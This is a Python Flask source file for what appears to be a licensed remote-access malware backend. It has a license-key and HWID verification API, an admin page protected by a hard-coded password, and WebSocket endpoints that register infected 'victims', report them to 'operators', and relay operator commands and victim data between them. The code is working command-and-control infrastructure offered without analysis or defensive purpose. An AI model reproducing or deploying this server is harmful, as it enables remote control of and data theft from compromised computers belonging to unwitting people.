from flask import Flask, request, jsonify, render_template_string
from flask_sock import Sock
import sqlite3
import os
import secrets
import struct

app = Flask(__name__)
sock = Sock(app)
DB_FILE = "licenses.db"
ADMIN_PASS = "adadmin!"

victims = {}
operators = set()

def init_db():
    conn = sqlite3.connect(DB_FILE)
    conn.execute('''
        CREATE TABLE IF NOT EXISTS licenses (
            key TEXT PRIMARY KEY,
            hwid TEXT,
            lang TEXT DEFAULT 'ko',
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    
    try:
        conn.execute("ALTER TABLE licenses ADD COLUMN lang TEXT DEFAULT 'ko'")
    except sqlite3.OperationalError:
        pass
    
    if os.path.exists("licenses.txt"):
        with open("licenses.txt", "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if line:
                    parts = line.split(',')
                    key = parts[0].strip()
                    lang = parts[1].strip() if len(parts) > 1 else 'ko'
                    try:
                        conn.execute("INSERT OR REPLACE INTO licenses (key, lang) VALUES (?, ?)", (key, lang))
                    except:
                        pass
                        
    conn.commit()
    conn.close()

init_db()

@app.route('/verify', methods=['POST'])
def verify():
    data = request.json
    if not data or 'key' not in data or 'hwid' not in data:
        return jsonify({"valid": False, "msg": "Bad Request"}), 400
    key = data['key'].strip()
    hwid = data['hwid'].strip()
    conn = sqlite3.connect(DB_FILE)
    cur = conn.cursor()
    cur.execute("SELECT hwid, lang FROM licenses WHERE key = ?", (key,))
    row = cur.fetchone()
    if not row:
        conn.close()
        return jsonify({"valid": False, "msg": "Invalid Key"}), 401
    
    saved_hwid = row[0]
    lang = row[1] if row[1] else 'ko'
    
    if saved_hwid is None or saved_hwid == "":
        cur.execute("UPDATE licenses SET hwid = ? WHERE key = ?", (hwid, key))
        conn.commit()
        conn.close()
        return jsonify({"valid": True, "msg": "Registered", "lang": lang}), 200
    elif saved_hwid == hwid:
        conn.close()
        return jsonify({"valid": True, "msg": "OK", "lang": lang}), 200
    else:
        conn.close()
        return jsonify({"valid": False, "msg": "HWID Mismatch"}), 403

@app.route('/admin', methods=['GET', 'POST'])
def admin():
    if request.method == 'POST':
        pw = request.form.get('pw')
        lang = request.form.get('lang', 'ko')
        if pw == ADMIN_PASS:
            new_key = f"SUPR-{secrets.token_hex(2).upper()}-{secrets.token_hex(2).upper()}-{secrets.token_hex(2).upper()}"
            conn = sqlite3.connect(DB_FILE)
            try:
                conn.execute("INSERT INTO licenses (key, lang) VALUES (?, ?)", (new_key, lang))
                conn.commit()
                return f"<h1>생성됨: {new_key} (언어: {lang})</h1><p>licenses.txt 추가 형식: <b>{new_key},{lang}</b></p><a href='/admin'>뒤로</a>"
            except sqlite3.IntegrityError:
                return "<h1>키 중복!</h1><a href='/admin'>뒤로</a>"
            finally:
                conn.close()
        else:
            return "<h1>비번 틀림</h1><a href='/admin'>뒤로</a>"
            
    return '''
    <form method="POST">
        관리자 비번: <input type="password" name="pw"><br><br>
        언어 선택: 
        <select name="lang">
            <option value="ko">한국어</option>
            <option value="en">English</option>
        </select><br><br>
        <button type="submit">키 생성</button>
    </form>
    '''

@sock.route('/ws/victim')
def ws_victim(ws):
    victim_id = "Unknown"
    try:
        init_data = ws.receive()
        if init_data and len(init_data) > 5:
            p_type = struct.unpack('B', init_data[4:5])[0]
            if p_type == 0x01:
                hwid_bytes = init_data[5:]
                victim_id = hwid_bytes.decode('utf-8', errors='ignore').strip()
            
        if not victim_id:
            victim_id = "Unknown_PC"
            
        print(f"[+] Victim connected: {victim_id}")
        victims[victim_id] = ws
        
        # 운영자에게 피해자 HWID 알림 (0x01 패킷)
        hwid_bytes = victim_id.encode('utf-8')
        payload = hwid_bytes
        length = struct.pack('!I', len(payload) + 1)
        packet = length + struct.pack('B', 0x01) + payload
        
        for op in list(operators):
            try: op.send(packet)
            except: pass

        while True:
            data = ws.receive()
            if data:
                for op in list(operators):
                    try: op.send(data)
                    except: pass
    except Exception as e:
        print(f"[-] Victim error: {e}")
    finally:
        if victim_id in victims: del victims[victim_id]

@sock.route('/ws/operator')
def ws_operator(ws):
    print("[+] Operator connected")
    operators.add(ws)
    
    # 새로 접속한 운영자에게 현재 접속 중인 피해자 목록 전송
    for vid in victims.keys():
        hwid_bytes = vid.encode('utf-8')
        payload = hwid_bytes
        length = struct.pack('!I', len(payload) + 1)
        packet = length + struct.pack('B', 0x01) + payload
        try: ws.send(packet)
        except: pass

    try:
        while True:
            data = ws.receive()
            if data and len(data) > 4:
                hwid_len = struct.unpack('i', data[0:4])[0]
                target_hwid = data[4:4+hwid_len].decode('utf-8', errors='ignore')
                actual_payload = data[4+hwid_len:]
                
                if target_hwid in victims:
                    try: victims[target_hwid].send(actual_payload)
                    except: pass
    except Exception as e:
        print(f"[-] Operator error: {e}")
    finally:
        if ws in operators: operators.remove(ws)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
